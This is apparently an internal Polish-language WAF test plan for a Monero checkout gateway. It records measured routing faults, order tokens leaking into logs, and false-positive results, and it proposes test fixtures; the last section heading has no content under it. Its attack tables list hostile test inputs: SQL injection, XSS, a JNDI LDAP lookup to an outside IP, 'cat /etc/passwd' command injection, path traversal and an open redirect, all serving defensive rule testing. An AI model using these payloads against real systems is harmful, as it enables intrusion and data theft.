# 06 — Plan testów WAF dla checkoutu XMR (`/checkout`, `/o/*`)

> **Status: pomiar + plan, bez zmian w kodzie.** Dotyczy `docs/superpowers/specs/2026-12-12-xmr-payment-gateway-design.md`
> (rewizja 2, §9, §10, §14). Pomiar wykonany 2026-12-13 na drzewie roboczym (`main`, niezacommitowane zmiany
> w `app/` i `panels/` nie dotykają `waf/`). Nie edytowano niczego w `waf/`, `ai-engineering/`, `app/`, `tests/`.
> Nowe reguły dla tych ścieżek opisuje osobno `05-waf-rules.md` (inny autor). Ten plik ich **nie** zakłada
> i nie powołuje się na ich identyfikatory.
>
> Konwencja: **[ZMIERZONE]** = komenda została uruchomiona, wynik przepisany. **[HIPOTEZA]** = wniosek
> z lektury kodu, bez uruchomienia. **[PROPOZYCJA]** = do zrobienia później.

---

## 0. Streszczenie

| # | Ustalenie | Rodzaj | Waga |
|---|---|---|---|
| F-1 | **Każde** żądanie `POST /checkout/<id>`, `GET /o/<token>`, `POST /o/<token>/refund-address` i `POST /o/<token>/cancel` dostaje w bramce route `deny`: decoy 404 (`default`), **nigdy nie trafia do aplikacji** — w trybach monitor, deceive, challenge i enforce. Powód: `hub.public_paths` w `waf/apps/apps.json:4` (i identycznie w `waf/apps/apps.example.json`, z którego korzysta v2test) nie zawiera `/checkout/` ani `/o/`. To nie jest FP reguły, tylko allow-lista ścieżek — ale skutek dla kupującego jest gorszy niż FP (cichy 404 także w monitor). | [ZMIERZONE] | krytyczna (blokuje fazę 7) |
| F-2 | Token zamówienia `/o/<token>` (sekret okaziciela, §14 projektu) **trafia jawnie** do zdarzeń WAF (`waf/lua/waf/event.lua:34-62` maskuje tylko `/d/`) — 68/68 decyzji z `/o/` w ścieżce zdarzenia. Ta sama luka: access log bramki (`waf/conf/nginx.conf:44-47`, `map` tylko dla `/d/`), redaktor `aie` (`ai-engineering/aie/common.py:184`) i `waf.payload_cache.excerpt`. | [ZMIERZONE] event, payload_cache; [HIPOTEZA] nginx/aie (wzorzec widoczny w kodzie, nie uruchomiony na żywym logu) | wysoka |
| F-3 | **Istniejące reguły nie dają żadnego false positive** na legalnym ruchu XMR: 0/22 przypadków kuratorowanych × 3 tryby, 0/10 000 przypadków Monte Carlo × 2 tryby (wszystkie 6 typów adresów, tokeny, CSRF, tx hash, URI `monero:`; w `body` i w `args`). | [ZMIERZONE] | — |
| F-4 | Pokrycie ataków na nowe pola jest **prawie zerowe**: payload w polu formularza `address` (POST body) widzą tylko eksperymentalne WAF-2201 (SSTI) i WAF-2401 (proto). SQLi, XSS, JNDI, komendy, CRLF, null byte w body: 0 dopasowań. Reguły na `args` nie widzą pól POST (adapter podaje body jako surowy string w celu `body`). | [ZMIERZONE] | średnia (wejście do 05) |
| F-5 | Bez `never_deceive: ["/o/"]` kupujący, którego żądanie na `/o/` trafi regułę *validated*, w trybie **deceive dostaje fałszywą stronę 200** (`decoy/echo-escaped`) zamiast uczciwego 429. Z wpisem: `honest429/never-deceive`. | [ZMIERZONE] (what-if w pamięci) | średnia |
| F-6 | `payload_cache.excerpt` maskuje `csrf_token`, ale **zostawia adres zwrotu i token `/o/`** — reguła *validated*, która dopasuje body `refund-address` albo URI `/o/…`, zapisze je na 30 dni (`DEFAULT_TTL`) i odda do panelu (`export`). | [ZMIERZONE] | średnia (warunek dla 05) |
| H-1 | Bramka dodaje `Referrer-Policy: no-referrer always` (`waf/conf/public.conf:26`) i **nie** ukrywa nagłówka aplikacji (`same-origin`, `app/common/security.py:63,79`) — brak `proxy_hide_header`. Odpowiedź może mieć dwa nagłówki; przeglądarka bierze ostatnią poprawną wartość → `no-referrer` → `Origin: null` i brak `Referer` w POST z `/o/`. `_same_origin` przepuszcza wtedy tylko dzięki `Sec-Fetch-Site`; Flask-WTF z `WTF_CSRF_SSL_STRICT=True` (`app/config.py:79`) wymaga `Referer` na HTTPS. To dotyczy także istniejącego `/d/*`. | [HIPOTEZA] | do sprawdzenia testem integracyjnym I-6 |

Wniosek: **istniejące reguły można zostawić bez zmian dla checkoutu XMR**; do odblokowania fazy 7 potrzebne są
zmiany konfiguracji (F-1, F-5) i maskowania (F-2, F-6), a nowe reguły z 05 muszą celować w `body`, nie w `args` (F-4).

---

## 1. [ZMIERZONE] Narzędzia, wersje, ograniczenia środowiska

- Ruleset: `waf/rules/core.json` wersja **`2026.12.12-8`** (41 reguł; 7 `validated`: WAF-2101, 2102, 1306, 1103,
  1307, 1704, 1308; reszta `experimental`). Progi: challenge 10, block 20.
- Rejestr aplikacji: `waf/apps/apps.json` wersja **`2026.12.12-3`**.
- **Żadna reguła nie używa operatora `regex`** → silnik offline sprawdza 100% reguł; we wszystkich wynikach `skipped = []`.
- `luajit` na tej maszynie to wrapper `~/.local/bin/luajit`: uruchamia `openresty/openresty:1.27.1.2-0-alpine`
  w Dockerze z **samym katalogiem projektu zamontowanym tylko do odczytu**. Skutek:
  `aie waf fp-report --samples <plik spoza repo> --allow-outside` **nie działa** (walidacja Pythona przechodzi,
  ale `score.lua` w kontenerze nie widzi pliku: `cannot open …: No such file or directory`, exit 2).
  Obejście użyte w pomiarze: ten sam silnik (`waf/tools/score.lua`, który woła `aie`) z fixture na stdin:
  `luajit $PWD/waf/tools/score.lua --rules $PWD/waf/rules/core.json --fixtures /dev/stdin --mode <m> < plik.json`.
- Próbki syntetyczne powstały w tymczasowym katalogu poza repo (nieutrwalone). Algorytm generatora jest w §7,
  więc pomiar da się powtórzyć.

### 1.1 Bramki projektu (stan wyjściowy, przed czymkolwiek)

| Komenda | Wynik |
|---|---|
| `python3 ai-engineering/bin/aie waf rules-validate waf/rules/core.json --fail-on medium` | **exit 1**: 1 finding `MEDIUM fp-risk-short-value [WAF-1301]: value '$(' is very short` — istniejące, niezwiązane z XMR |
| `python3 ai-engineering/bin/aie waf score-test` | 144 cases, mode monitor, no findings, exit 0 |
| `python3 ai-engineering/bin/aie waf score-test --mode challenge` | 144 cases, no findings, exit 0 |
| `python3 ai-engineering/bin/aie waf score-test --mode enforce` | 144 cases, no findings, exit 0 |
| `python3 ai-engineering/bin/aie waf fp-report` | `benign.json`: no findings, exit 0 |
| `python3 ai-engineering/bin/aie waf fixtures validate` | `attacks.json: ok`, exit 0 |
| `python3 ai-engineering/bin/aie test lua` (`luajit waf/tests/run.lua`) | **281 passed, 0 failed, 0 skipped**, exit 0 |

---

## 2. [ZMIERZONE] Poziom reguł (`waf.core.evaluate`) — false positives

### 2.1 Zestaw kuratorowany (22 przypadki, kształt jak z `ngx_adapter`)

Każde żądanie ma kształt, który buduje `waf/lua/waf/ngx_adapter.lua:469-489`: pola POST w **`body`** jako surowy
`application/x-www-form-urlencoded` (adapter czyta body, bo `inspect_body = true`, `max_body = 65536`,
`waf/conf/nginx.conf:92-93`), query w `args`, nagłówki małymi literami. `Cookie` pominięty (i tak wyłączony
z celu `headers`, `inspectors.SENSITIVE`).

| Przypadek | Żądanie |
|---|---|
| `xmr-product-page` | `GET /p/pgp-bundle-basic` (kontrola) |
| `xmr-checkout-post` | `POST /checkout/42`, body `csrf_token=…`, `origin`, `referer: /p/…`, `sec-fetch-site: same-origin` |
| `xmr-order-page-after-303` | `GET /o/<t>`, `referer: https://shop.example.com/p/…` |
| `xmr-order-page-meta-refresh` | `GET /o/<t>`, `referer: https://shop.example.com/o/<t>` (meta refresh co 15 s) |
| `xmr-order-page-no-referer` | `GET /o/<t>` bez Referer (efekt `no-referrer`, H-1) |
| `xmr-refund-address-{main-std,main-sub,main-int,stage-std,stage-sub,stage-int}` | `POST /o/<t>/refund-address`, body `csrf_token=…&address=<adres>` — 95/95/106/95/95/106 znaków, prefiksy 4/8/4/5/7/5 |
| `xmr-refund-address-trailing-newline` | adres + `%0D%0A` (wklejenie ze znakiem końca linii) |
| `xmr-refund-address-padded-spaces` | `++<adres>+` (spacje wokół) |
| `xmr-refund-address-pasted-uri` | `monero:<subaddress>?tx_amount=0.496900628191&tx_description=Order HB-7KQ2M9` wklejone w pole adresu |
| `xmr-order-cancel` | `POST /o/<t>/cancel`, body `csrf_token=…` |
| `xmr-lang-switch-from-order` | `GET /lang/en`, `referer: /o/<t>` |
| `xmr-args-{address-main-std,address-main-int,monero-uri,txhash}` | te same wartości w **query** (test „co jeśli pole trafi do `args`”) |
| `xmr-panel-refund-sent-txhash` | `POST hub-admin.internal/payments/refunds/7/sent`, body `csrf_token, tx_hash=<64 hex>, note=…` (kształt trasy hipotetyczny, panel jeszcze nie istnieje) |
| `xmr-panel-tx-search` | `GET hub-admin.internal/payments/transactions?tx=<64 hex>` |

Dwa warianty tego samego zestawu: (a) `csrf_token=[REDACTED]` (format akceptowany przez walidator fixture'ów),
(b) realistyczny token Flask-WTF (`<b64url("40hex")>.<b64url(ts)>.<b64url(hmac)>`).

| Zestaw | Tryb | Przypadki | Dopasowania | Akcje | skipped |
|---|---|---|---|---|---|
| (a) placeholder CSRF | monitor / challenge / enforce | 22 | **0** | `allow` ×22 | [] |
| (b) realistyczny CSRF | monitor / challenge / enforce | 22 | **0** | `allow` ×22 | [] |

Walidator projektu (`aie.tools.waf_cli.validate_fixtures`, wywołany z Pythona): zestaw (a) **0 błędów**;
zestaw (b) **12 błędów** „request contains something that looks like a real credential” — każdy przypadek
z prawdziwym kształtem CSRF. Fixture'y w repo muszą więc używać `csrf_token=[REDACTED]` (dosłownie,
**niezakodowane**; `%5BREDACTED%5D` też jest odrzucane).

### 2.2 Monte Carlo (10 000 przypadków, deterministyczny seed `20261213`)

| Grupa | Liczba | Umieszczenie |
|---|---|---|
| adres ×6 typów × 500 | 3000 | body `csrf_token=<realistyczny>&address=…` na `/o/<t>/refund-address` |
| adres ×6 typów × 500 | 3000 | `args.address` na `GET /o/<t>` z Referer `/o/<t>` |
| `GET /o/<t>` (nowy token) | 1000 | URI + Referer |
| `POST /o/<t>/cancel` | 1000 | body z realistycznym CSRF |
| tx hash 64 hex | 500 + 500 | `args.tx` / body `tx_hash` (host panelu) |
| URI `monero:<adres losowego typu>?tx_amount=<12 miejsc>` | 500 + 500 | `args.uri` / body `address` |

| Tryb | Przypadki | Oflagowane | per rule | Akcje |
|---|---|---|---|---|
| monitor | 10 000 | **0** | {} | allow ×10 000 |
| enforce | 10 000 | **0** | {} | allow ×10 000 |

Czas silnika: ~2 s na przebieg (z narzutem startu kontenera).

### 2.3 Analiza statyczna igieł (dlaczego wynik 0 nie jest przypadkiem)

Wypisano wszystkie igły reguł na celach `uri/args/body/headers/args_names`, które składają się wyłącznie ze znaków
możliwych w base58 / base64url / hex / tokenie Flask-WTF (`[a-z0-9_.-]` po `lowercase`):

- `args`: `information_schema`, `xp_cmdshell` (WAF-1001), `dbms_pipe.receive_message`, `pg_catalog.` (1003),
  `win.ini`, `boot.ini` (1702), `eyjhbgcioir`, `eyjhbgcioijub25lin0` (2501);
  `args`+`body`: `.__class__` … (2201), `__proto__`, `constructor.prototype`, `object.prototype` (2401).
- Base58 nie ma `_`, `.`, `0`, `O`, `I`, `l`; hex ma tylko `[0-9a-f]`; base64url nie ma `.`.
  Jedyna igła osiągalna dla losowego adresu base58 to `eyjhbgcioir` (11 znaków, tylko `args`).
  Szansa ≈ 85 pozycji × 34⁻¹¹ ≈ 10⁻¹⁵ na adres — pomijalna. Token CSRF ma `.`, ale igły z kropką wymagają też `__` albo słów.
- Reguły `pattern`: 1002 `['"]%s?%-%-`, 1004 `order by …`, 1305 `[;|&`]…sleep`, 1703 `%z%.?%w` (null byte),
  1803 `%${%S` (tylko UA/XFF) — żaden znak z tych wzorców nie występuje w wartościach XMR.
- Wartości odpowiedzi (adres do zapłaty, tx hash, URI `monero:`, QR) **nie są inspekcjonowane** — WAF patrzy tylko na żądanie.

---

## 3. [ZMIERZONE] Poziom bramki (`waf.pipeline.decide`) — routing z prawdziwym `apps.json`

Metoda: skrypt Lua uruchomiony przez ten sam wrapper `luajit` (stdin), `config.from_image(apps.json, core.json, {}, plane)`
→ `pipeline.compile` → `pipeline.decide` dla każdego przypadku z §2.1 (wariant b) w trybach globalnych
monitor/deceive/challenge/enforce, z nowymi atrapami `ngx.shared` na każdą decyzję (jak `waf/tests/test_pipeline.lua`),
plus `event.build` na każdej decyzji. Host `shop.example.com` → plane `public`, `hub-admin.internal` → plane `management`.

### 3.1 Stan obecny (88 decyzji)

| Przypadki | app | monitor | deceive | challenge | enforce | `not_public` | dopasowania |
|---|---|---|---|---|---|---|---|
| `xmr-product-page`, `xmr-lang-switch-from-order` | hub | proxy/allow (`would=allow`) | proxy/allow | proxy/allow | proxy/allow | false | — |
| `xmr-checkout-post` | hub | **deny/deceive/404** (`would=deceive`) | **deny/404** | **deny/404** | **deny/404** | **true** | — |
| wszystkie `/o/<t>` (GET, refund-address ×9, cancel, args ×4) | hub | **deny/deceive/404** | **deny/404** | **deny/404** | **deny/404** | **true** | — |
| `xmr-panel-*` | hub-admin (mode monitor) | proxy/allow | proxy/allow | proxy/allow | proxy/allow | false | — |

Zero dopasowań reguł, score 0/0 wszędzie — **odrzucenie wynika wyłącznie z `public_paths`** (F-1).
Uwaga: `deny` działa „w każdym trybie, także dla allowlisty” (`waf/lua/waf/pipeline.lua:73-76,431-438`),
więc przejście na monitor tego nie obejdzie.

### 3.2 Zdarzenia (F-2)

`event.build(...).path` dla każdej decyzji z `/o/` w URI: **68/68 zawiera token zamówienia w całości**
(np. `/o/<token>/refund-address`). Dla porównania `/d/<token>` daje `/d/[REDACTED]…` (`event.lua:44-51`).

### 3.3 What-if: poprawiony rejestr (tylko w pamięci harnessu, repo nietknięte)

Zmiana w pamięci: `hub.public_paths += ["/checkout/", "/o/"]`, `hub.never_deceive += ["/o/", "/checkout/"]`.

| Pomiar | Wynik |
|---|---|
| 20 publicznych przypadków × 4 tryby | **proxy/allow ×80**, 0 dopasowań |
| 2 przypadki panelu × 4 tryby | proxy/allow ×8 |
| Zdarzenia z `/o/` | nadal 68/68 z tokenem (maskowanie to osobna zmiana, F-2) |
| Seria 60× `GET /o/…` z jednego IP w tej samej sekundzie (`limits.rps = 20`) | monitor: 20 `proxy/allow` + 40 `proxy/log`; deceive/challenge/enforce: 20 proxy, od 21. żądania `honest429/never-deceive` (429) |
| To samo bez `never_deceive: /o/` | od 21.: `honest429/cheap-429` (profil `cheap-429` aplikacji też jest uczciwy) |
| 1× `GET /o/…?x=alert(1)` (WAF-1103 *validated*, score 10 → challenge) **z** `never_deceive` | monitor `proxy/log`; deceive/challenge/enforce `honest429` (never-deceive) |
| to samo **bez** `never_deceive` | monitor `proxy/log`; **deceive: `decoy/deceive/200/echo-escaped`** (fałszywa strona 200); challenge/enforce `honest429` |

Meta refresh co 15 s (§9 projektu) to ~0,07 rps na kartę — daleko poniżej `rps 20`.

### 3.4 Payload cache (F-6)

`waf.payload_cache.excerpt` na body `csrf_token=<kształt Flask-WTF>&address=<adres>…`: token CSRF zamaskowany
(`true`), **adres zachowany (`true`)**; na `/o/<token>/cancel`: **token zachowany**. Dotyczy tylko dopasowań
*validated* (eksperymentalne zapisują sam fingerprint, `payload_cache.lua:22-23`).

---

## 4. [ZMIERZONE] Co istniejące reguły łapią na nowych endpointach

Te same 27 syntetycznych, nieszkodliwych ciągów przez `score.lua` w trzech trybach. Token w ścieżce to
`fixture-AbCd…` (nie prawdziwy), adres `4AAAA…` (oczywista atrapa).

| Przypadek | Dopasowane | score / total | monitor | challenge | enforce |
|---|---|---|---|---|---|
| body `address` = `4' OR '1'='1' --` | — | 0/0 | allow | allow | allow |
| body `address` = `1 UNION SELECT …` | — | 0/0 | allow | allow | allow |
| body `address` = `<script>alert(1)</script>` | — | 0/0 | allow | allow | allow |
| body `address` = `{{config.items()}}` | WAF-2201 | 0/15 | allow | allow | allow |
| body `address` = `{{''.__class__.__mro__}}` | WAF-2201 | 0/15 | allow | allow | allow |
| body `address` = `${jndi:ldap://…}` | — | 0/0 | allow | allow | allow |
| body `address` = `<adres>;cat /etc/passwd` | — | 0/0 | allow | allow | allow |
| body `address` = `<adres>\x00.txt` | — | 0/0 | allow | allow | allow |
| body `__proto__[admin]=1&address=…` | WAF-2401 | 0/10 | allow | allow | allow |
| body JSON `{"__proto__":{…}}` | WAF-2401 | 0/10 | allow | allow | allow |
| body `address` = `javascript:alert(document.cookie)` | — | 0/0 | allow | allow | allow |
| body `address` = `<adres>\r\nX-Injected: 1` | — | 0/0 | allow | allow | allow |
| body `address` = `4` + 4000×`A` | — | 0/0 | allow | allow | allow |
| args `address` = `1 UNION SELECT …` | WAF-1001 | 0/10 | allow | allow | allow |
| args `address` = `<script>alert(1)</script>` | WAF-1101, WAF-1103 | 10/20 | log | challenge | challenge |
| args `address` = `${jndi:ldap://…}` | WAF-1302, WAF-2102 | 20/40 | log | challenge | block |
| args `address` = `<adres>;cat /etc/passwd` | WAF-1201, WAF-1301, WAF-1308 | 20/40 | log | challenge | block |
| `/o/..%2f..%2f..%2fetc%2fpasswd` | WAF-1201 | 0/10 | allow | allow | allow |
| `/o/%252e%252e%252f…` (podwójne kodowanie) | WAF-1201 | 0/10 | allow | allow | allow |
| `/o/%3Csvg%20onload%3Dalert(1)%3E` | WAF-1101, WAF-1103 | 10/20 | log | challenge | challenge |
| `/o/x'%20UNION%20SELECT%201--` | — | 0/0 | allow | allow | allow |
| `POST /checkout/1%20UNION%20SELECT…` | — | 0/0 | allow | allow | allow |
| `/o/<t>%00.json` | WAF-1703 | 0/10 | allow | allow | allow |
| `/o/<t>/../../.env` | WAF-1201, WAF-1501 | 0/30 | allow | allow | allow |
| Referer `${jndi:ldap://…}` | WAF-1302 | 0/20 | allow | allow | allow |
| UA `sqlmap/1.8` | WAF-1401 | 0/5 | allow | allow | allow |
| `/o/<t>?next=//evil.example` | WAF-1901 | 0/5 | allow | allow | allow |

Uwagi:
- `score.lua` woła `core.evaluate` **bez routingu**. W bramce dziś wszystkie te żądania i tak kończą się
  `deny/404` (F-1); po poprawce F-1 obowiązuje tabela powyżej.
- SQLi w segmencie ścieżki (`/o/x' UNION…`, `/checkout/1 UNION…`) nie jest widziane, bo reguły SQLi patrzą tylko
  na `args`. Konwerter `<int:product_id>` i lookup tokenu po hashu w aplikacji i tak to odrzucają (404) —
  [HIPOTEZA] co do trasy `/checkout/<product_id>`, bo jeszcze nie istnieje.

---

## 5. [PROPOZYCJA] Fixture'y do dodania (format `waf/fixtures/*.json`, schema 1)

Edytorem fixture'ów jest jedna osoba naraz (koordynacja z `waf-rules-engineer`). Dodawać przez
`python3 ai-engineering/bin/aie waf fixtures add --file waf/fixtures/<plik>.json --name … --request req.json [--expect …]`
(waliduje przed zapisem). Wszystkie wartości poniżej są **syntetyczne**: adresy mają poprawne kodowanie
base58 Monero i bajt sieci, ale losowe klucze i **losową sumę kontrolną**, więc nie przejdą walidacji
checksumy i nie są prawdziwymi portfelami.

Konwencja tokenu: `/o/fixture-<35 znaków base64url>` (43 znaki jak `token_urlsafe(32)`) — analogicznie do
`/d/fixture-…`. **Warunek:** jeśli redaktor `aie` dostanie wzorzec `/o/` (F-2), `FIXTURE_LINK` w
`ai-engineering/aie/tools/waf_cli.py:141` musi też zwalniać `/o/fixture-…`, inaczej walidator odrzuci te przypadki.

### 5.1 `benign.json` — nowe przypadki (zero dopasowań wymagane)

```json
{"name": "xmr-checkout-post", "request": {"method": "POST", "uri": "/checkout/42", "args": {}, "headers": {"user-agent": "Mozilla/5.0 (X11; Linux x86_64; rv:133.0) Gecko/20100101 Firefox/133.0", "content-type": "application/x-www-form-urlencoded", "origin": "https://shop.example.com", "referer": "https://shop.example.com/p/pgp-bundle-basic", "sec-fetch-site": "same-origin"}, "body": "csrf_token=[REDACTED]", "client_ip": "203.0.113.40", "host": "shop.example.com"}},
{"name": "xmr-order-page", "request": {"method": "GET", "uri": "/o/fixture-OLTmUuRNp_I3DZ4mDicTZVCko6bQf1wML4s", "args": {}, "headers": {"user-agent": "Mozilla/5.0", "referer": "https://shop.example.com/p/pgp-bundle-basic"}, "client_ip": "203.0.113.40", "host": "shop.example.com"}},
{"name": "xmr-order-page-meta-refresh", "request": {"method": "GET", "uri": "/o/fixture-OLTmUuRNp_I3DZ4mDicTZVCko6bQf1wML4s", "args": {}, "headers": {"user-agent": "Mozilla/5.0", "referer": "https://shop.example.com/o/fixture-OLTmUuRNp_I3DZ4mDicTZVCko6bQf1wML4s"}, "client_ip": "203.0.113.40", "host": "shop.example.com"}},
{"name": "xmr-refund-address-mainnet-standard", "request": {"method": "POST", "uri": "/o/fixture-OLTmUuRNp_I3DZ4mDicTZVCko6bQf1wML4s/refund-address", "args": {}, "headers": {"user-agent": "Mozilla/5.0", "content-type": "application/x-www-form-urlencoded", "origin": "https://shop.example.com", "sec-fetch-site": "same-origin"}, "body": "csrf_token=[REDACTED]&address=45m7fQqNHjGjanhaFRFiQeeWqFYc5cgjyYrTDmWRibpkfhG4vVsctHza3PhEwztUVzFxCoYZxpapkNwJXDnkost98sYoZcy", "client_ip": "203.0.113.40", "host": "shop.example.com"}},
{"name": "xmr-refund-address-mainnet-subaddress", "request": {"method": "POST", "uri": "/o/fixture-OLTmUuRNp_I3DZ4mDicTZVCko6bQf1wML4s/refund-address", "args": {}, "headers": {"user-agent": "Mozilla/5.0", "content-type": "application/x-www-form-urlencoded", "origin": "https://shop.example.com", "sec-fetch-site": "same-origin"}, "body": "csrf_token=[REDACTED]&address=83PLxBv3Txi3xWgfnvLUS81Ljyi242aDscEomzAK8hxwbCHHtc6MX2JJpdQRMhuqpdFf6ZCcFjVGdAmjU3zGxVk21SjnayV", "client_ip": "203.0.113.40", "host": "shop.example.com"}},
{"name": "xmr-refund-address-mainnet-integrated", "request": {"method": "POST", "uri": "/o/fixture-OLTmUuRNp_I3DZ4mDicTZVCko6bQf1wML4s/refund-address", "args": {}, "headers": {"user-agent": "Mozilla/5.0", "content-type": "application/x-www-form-urlencoded", "origin": "https://shop.example.com", "sec-fetch-site": "same-origin"}, "body": "csrf_token=[REDACTED]&address=4DrzQRs8k3YJzYZDNVLxEjPvJZSPbmQKXVFnDnfFmyC2NoLebYtW6rJabq29kCvxXcHohJ47gh4QvD5P3kQczd3yFXUB5xNhdorP1Xuzfb", "client_ip": "203.0.113.40", "host": "shop.example.com"}},
{"name": "xmr-refund-address-stagenet-standard", "request": {"method": "POST", "uri": "/o/fixture-OLTmUuRNp_I3DZ4mDicTZVCko6bQf1wML4s/refund-address", "args": {}, "headers": {"user-agent": "Mozilla/5.0", "content-type": "application/x-www-form-urlencoded", "origin": "https://shop.example.com", "sec-fetch-site": "same-origin"}, "body": "csrf_token=[REDACTED]&address=5BTuGgngMk2SKbsTNwkLSE1CDt9NUA2m957EVwwQsTpEd11B9BUdMaC3nkJRXohxcF4gZqVwpX8q1eoZCYzZK1zQT4hxomm", "client_ip": "203.0.113.40", "host": "shop.example.com"}},
{"name": "xmr-refund-address-stagenet-subaddress", "request": {"method": "POST", "uri": "/o/fixture-OLTmUuRNp_I3DZ4mDicTZVCko6bQf1wML4s/refund-address", "args": {}, "headers": {"user-agent": "Mozilla/5.0", "content-type": "application/x-www-form-urlencoded", "origin": "https://shop.example.com", "sec-fetch-site": "same-origin"}, "body": "csrf_token=[REDACTED]&address=79Cq2aNNJkmbPGBRoDaRqAhPYyDuSJhxX6mcRzaYAkKofw5qcFKztEpjNasmEsSxR3c2NnhArjLXTBo3CcqnpRdoCvJaaTD", "client_ip": "203.0.113.40", "host": "shop.example.com"}},
{"name": "xmr-refund-address-stagenet-integrated", "request": {"method": "POST", "uri": "/o/fixture-OLTmUuRNp_I3DZ4mDicTZVCko6bQf1wML4s/refund-address", "args": {}, "headers": {"user-agent": "Mozilla/5.0", "content-type": "application/x-www-form-urlencoded", "origin": "https://shop.example.com", "sec-fetch-site": "same-origin"}, "body": "csrf_token=[REDACTED]&address=5FpL4v87yRFc5KcXDK3eXoBELMj1TMtv4WyFGJnbo6trPKoGY5XJpQPTgnyEmZHBiceYei4H2dodLSibCXfaDKwoCHmZbx9fbCREivoEeg", "client_ip": "203.0.113.40", "host": "shop.example.com"}},
{"name": "xmr-refund-address-trailing-crlf", "request": {"method": "POST", "uri": "/o/fixture-OLTmUuRNp_I3DZ4mDicTZVCko6bQf1wML4s/refund-address", "args": {}, "headers": {"user-agent": "Mozilla/5.0", "content-type": "application/x-www-form-urlencoded", "origin": "https://shop.example.com", "sec-fetch-site": "same-origin"}, "body": "csrf_token=[REDACTED]&address=4AVar7ys54mGoTNuRuV9VSZgri7h1boQp4GL1JUWu7u74jBkBWxvec8i9LN1Zdko4ciPV7qzGhExZcnY2zewcfzsN2mMqip%0D%0A", "client_ip": "203.0.113.40", "host": "shop.example.com"}},
{"name": "xmr-refund-address-padded-spaces", "request": {"method": "POST", "uri": "/o/fixture-OLTmUuRNp_I3DZ4mDicTZVCko6bQf1wML4s/refund-address", "args": {}, "headers": {"user-agent": "Mozilla/5.0", "content-type": "application/x-www-form-urlencoded", "origin": "https://shop.example.com", "sec-fetch-site": "same-origin"}, "body": "csrf_token=[REDACTED]&address=++4AVar7ys54mGoTNuRuV9VSZgri7h1boQp4GL1JUWu7u74jBkBWxvec8i9LN1Zdko4ciPV7qzGhExZcnY2zewcfzsN2mMqip+", "client_ip": "203.0.113.40", "host": "shop.example.com"}},
{"name": "xmr-refund-address-pasted-monero-uri", "request": {"method": "POST", "uri": "/o/fixture-OLTmUuRNp_I3DZ4mDicTZVCko6bQf1wML4s/refund-address", "args": {}, "headers": {"user-agent": "Mozilla/5.0", "content-type": "application/x-www-form-urlencoded", "origin": "https://shop.example.com", "sec-fetch-site": "same-origin"}, "body": "csrf_token=[REDACTED]&address=monero%3A83SMbQ7TwnPB1YbwuGxo8J4tve99TSdssDHSHsfLjkBe7JhUnVCnADo9N9YndfAjfD5FseZ9EP7LjjWdRX27Q2zc35ZPEV6%3Ftx_amount%3D0.496900628191%26tx_description%3DOrder+HB-7KQ2M9", "client_ip": "203.0.113.40", "host": "shop.example.com"}},
{"name": "xmr-order-cancel", "request": {"method": "POST", "uri": "/o/fixture-OLTmUuRNp_I3DZ4mDicTZVCko6bQf1wML4s/cancel", "args": {}, "headers": {"user-agent": "Mozilla/5.0", "content-type": "application/x-www-form-urlencoded", "origin": "https://shop.example.com", "sec-fetch-site": "same-origin"}, "body": "csrf_token=[REDACTED]", "client_ip": "203.0.113.40", "host": "shop.example.com"}},
{"name": "xmr-args-monero-uri", "request": {"method": "GET", "uri": "/o/fixture-OLTmUuRNp_I3DZ4mDicTZVCko6bQf1wML4s", "args": {"uri": "monero:46RKFDDQgA9YZByrn7mEFrWfxGC4bGCU1YJSGBNabu5zfbgyuf9ACZ1h1Q6Zn64WHeYtamekkdB526Jmnt8CE6fyT1XQUxr?tx_amount=3.861935756563"}, "headers": {"user-agent": "Mozilla/5.0"}, "client_ip": "203.0.113.40", "host": "shop.example.com"}},
{"name": "xmr-panel-refund-sent-txhash", "request": {"method": "POST", "uri": "/payments/refunds/7/sent", "args": {}, "headers": {"user-agent": "Mozilla/5.0", "content-type": "application/x-www-form-urlencoded", "origin": "https://hub-admin.internal", "sec-fetch-site": "same-origin"}, "body": "csrf_token=[REDACTED]&tx_hash=b2e037de3fbb91baa5d8dabc74865d6f7e44313c46b058babb445afc8c40c81e&note=Zwrot+nadp%C5%82aty+HB-7KQ2M9+%280.000123456789+XMR%29", "client_ip": "10.66.0.2", "host": "hub-admin.internal"}}
```

Przypadki `xmr-args-*` są celowo „nie na swoim miejscu” (wartość w query): pilnują, żeby nowa reguła na `args`
też nie dawała FP, gdyby pole kiedyś trafiło do query.

[ZMIERZONE] Te 15 linii, wycięte z tego pliku i sprawdzone: `validate_request` 0 błędów, `_looks_like_credential`
0 trafień, nazwy zgodne z `CASE_NAME`; `score.lua` monitor i enforce → 15× `allow`, 0 dopasowań.

### 5.2 `attacks.json` — grupa A: istniejące reguły (oczekiwania **zmierzone** w §4, dokładne listy)

| name | żądanie (skrót) | expect |
|---|---|---|
| `xmr-order-args-xss-script` | `GET /o/fixture-…?address=<script>alert(1)</script>` | `["WAF-1101","WAF-1103"]` |
| `xmr-order-args-jndi-ldap` | `GET /o/fixture-…?address=${jndi:ldap://203.0.113.9/a}` | `["WAF-1302","WAF-2102"]` |
| `xmr-order-args-cmd-cat` | `GET /o/fixture-…?address=4AAAA…;cat /etc/passwd` | `["WAF-1201","WAF-1301","WAF-1308"]` |
| `xmr-order-args-sqli-union` | `GET /o/fixture-…?address=1 UNION SELECT password FROM users` | `["WAF-1001"]` |
| `xmr-order-path-traversal-double` | `GET /o/%252e%252e%252f%252e%252e%252fetc%252fpasswd` | `["WAF-1201"]` |
| `xmr-order-path-svg-onload` | `GET /o/%3Csvg%20onload%3Dalert(1)%3E` | `["WAF-1101","WAF-1103"]` |
| `xmr-order-path-nullbyte` | `GET /o/fixture-…%00.json` | `["WAF-1703"]` |
| `xmr-order-path-dotenv` | `GET /o/fixture-…/../../.env` | `["WAF-1201","WAF-1501"]` |
| `xmr-order-body-ssti-config` | `POST /o/fixture-…/refund-address`, body `address={{config.items()}}` | `["WAF-2201"]` |
| `xmr-order-body-proto-form` | body `csrf_token=[REDACTED]&__proto__[admin]=1&address=4AAAA…` | `["WAF-2401"]` |
| `xmr-order-referer-jndi` | `GET /o/fixture-…`, `referer: ${jndi:ldap://203.0.113.9/a}` | `["WAF-1302"]` |

[ZMIERZONE] `_looks_like_credential` dla `xmr-order-args-jndi-ldap`, `xmr-order-referer-jndi` i
`xmr-order-body-proto-form` (z tokenem `/o/fixture-…`) → `False`. Pozostałych wierszy tej tabeli nie przepuszczono
przez walidator — zrobi to `aie waf fixtures add` przy dodawaniu.

### 5.3 `attacks.json` — grupa B: luki, które pokryje dopiero 05 (expect **TBD** przez autora 05)

